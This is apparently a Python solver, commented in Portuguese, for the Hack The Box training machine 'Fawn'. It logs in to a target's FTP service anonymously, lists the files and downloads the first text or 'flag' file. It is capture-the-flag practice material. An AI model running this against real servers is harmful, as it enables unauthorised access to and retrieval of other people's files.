#!/usr/bin/env python3
"""HTB Fawn — login FTP anonimo, lista e baixa a flag.
Uso: python fawn.py <target-ip>"""
import ftplib, io, sys

if len(sys.argv) < 2:
    print("uso: python fawn.py <target-ip>"); sys.exit(1)
host = sys.argv[1]

f = ftplib.FTP()
f.connect(host, 21, timeout=15)
print("welcome:", f.getwelcome())
f.login("anonymous", "anonymous")          # login anonimo

print("=== LIST ===")
lines = []
f.retrlines("LIST", lines.append)
print("\n".join(lines))

# baixa o primeiro .txt / arquivo com 'flag' no nome
target = None
for n in f.nlst():
    if n.lower().endswith(".txt") or "flag" in n.lower():
        target = n; break
if target:
    buf = io.BytesIO()
    f.retrbinary("RETR " + target, buf.write)
    print("=== %s ===" % target)
    print(buf.getvalue().decode(errors="replace").strip())
f.quit()
